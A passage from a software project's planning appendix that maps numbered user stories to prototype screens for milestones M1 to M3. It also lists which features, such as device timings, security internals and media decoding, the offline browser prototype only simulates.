| US-008 | SC-02, SC-38, SC-66 | US-100 | SC-09 | US-101 | SC-47, SC-44 |
| US-125 | SC-10, SC-37, SC-29, SC-39 | US-126 | SC-67 (and every screen's keyboard rules) | US-130 | SC-15 (tabletop, book) |
| US-131 | all (layout panel split-screen) | US-132 | SC-19 (right-click), rows (hover) | US-133 | SC-15 (S pane), SC-31, SC-27 |
| US-137 | SC-16 | US-138 | SC-15, SC-29 | US-102 | SC-64 (bypass offered per session, brief §9) |
| US-025 | SC-15, SC-69 | US-032 | SC-22 | US-033 | SC-23 |
| US-048 | SC-10, SC-54 | US-069 | SC-30 | US-070 | SC-70 |
| US-139 | SC-15, SC-19 | US-142 | SC-56, SC-19, SC-59 | US-149 | SC-57, SC-09 |
| US-143 | SC-22, SC-89..SC-95 | US-144 | SC-22, SC-96, SC-97 | US-145 | SC-15, SC-88 |
| US-146 | SC-15, SC-86, SC-87 | US-147 | SC-85, SC-15 | US-148 | SC-98 |
| US-150 | SC-22, SC-89..SC-95 | | | | |
| US-214, US-215 | SC-104, SC-15 | US-216 | SC-19, SC-106 | US-217, US-218 | SC-15, SC-88 |
| US-219 | SC-105 | US-220 | SC-14, SC-15 | US-221 | SC-15, SC-18 |
| US-222 | SC-15, SC-39 | US-223 | SC-56, SC-15, SC-09 | US-226 | SC-22, SC-107 |

### H.3 M3 (15)
| Story | SC | Story | SC | Story | SC |
|---|---|---|---|---|---|
| US-103 | SC-72 | US-104 | SC-51 | US-105 | SC-39 (partly) |
| US-106 | all (partly) | US-107 | SC-39 | US-108 | SC-81 |
| US-109 | SC-40 | US-110 | SC-01 | US-111 | SC-07 |
| US-112 | SC-07 | US-113 | SC-82 | US-114 | SC-31 |
| US-115 | SC-31 | US-116 | SC-31 | US-117 | SC-69 |

R2 screens SC-86..SC-98 come from owner addenda T, Y and Z (brief §25, §30, §31); the plan covers them with **US-143..US-148**
and **US-150**, mapped above from the SC references in `docs/plan/05-stories.md`. US-024 (drill-down) is covered by SC-15 and SC-85.

Problem reports (2026-12-23): US-210 (M1) → SC-81's record, SC-14, SC-15 error rows; US-211, US-212, US-213 (M3) → SC-39, SC-81.

Count: **141 of 141** M1–M3 stories mapped (80 M1, 46 M2, 15 M3), recounted against `docs/plan/05-stories.md` on 2026-12-21. Later/M4 surfaces also shown for parity: US-119
(SC-25), auto-archive (SC-50). Delete to trash and restore (SC-56, SC-57) are M2 (US-142, US-149, DEC-88).

### H.4 What the prototype cannot show (and why)
| Story or part | Why not shown | What it shows instead |
|---|---|---|
| US-016 (never slow down the computer) | Host-side hook timing; nothing runs on a computer | SC-08 copy states the 2 s rule |
| US-106 (full accessibility audit) | A process (TalkBack walk, audit report), not a screen | Prototype follows §0.5; it can be used as the audit's first target |
| US-105 (Indonesian) — full translation | Only a sample string set is translated in the prototype | Language switch with a sample of Indonesian strings (rest stays English, labelled) |
| Measured ACs: NFR timings and budgets (US-018.1, US-020.1/.5, US-023.2, US-017.5 500-row scroll, US-101.2 battery, US-057 FGS behaviour over hours, US-073 metered network) | Need a real device and network | Simulated timings with the clock; the panel's 4× speed |
| Security internals: Keystore key creation (US-003.1), signed answers (US-035), update signature (US-076), clipboard and screenshot flags (US-072), credential-file blocking at the SSH layer (US-066) | No real crypto, OS flags or SSH in a browser | The UI states and messages of each, driven by fake data |
| Real file rendering for PDF, audio, video, HEIF, notebooks (US-114..US-116, US-063 HEIF) | No decoders bundled (no dependencies, offline) | Simulated viewers with the right controls and metadata |
| Hardware keyboard attach/detach, stylus, real fold sensors (US-126, US-130, US-131) | Browser cannot attach devices | Panel toggles simulate keyboard attached, posture and hinge |
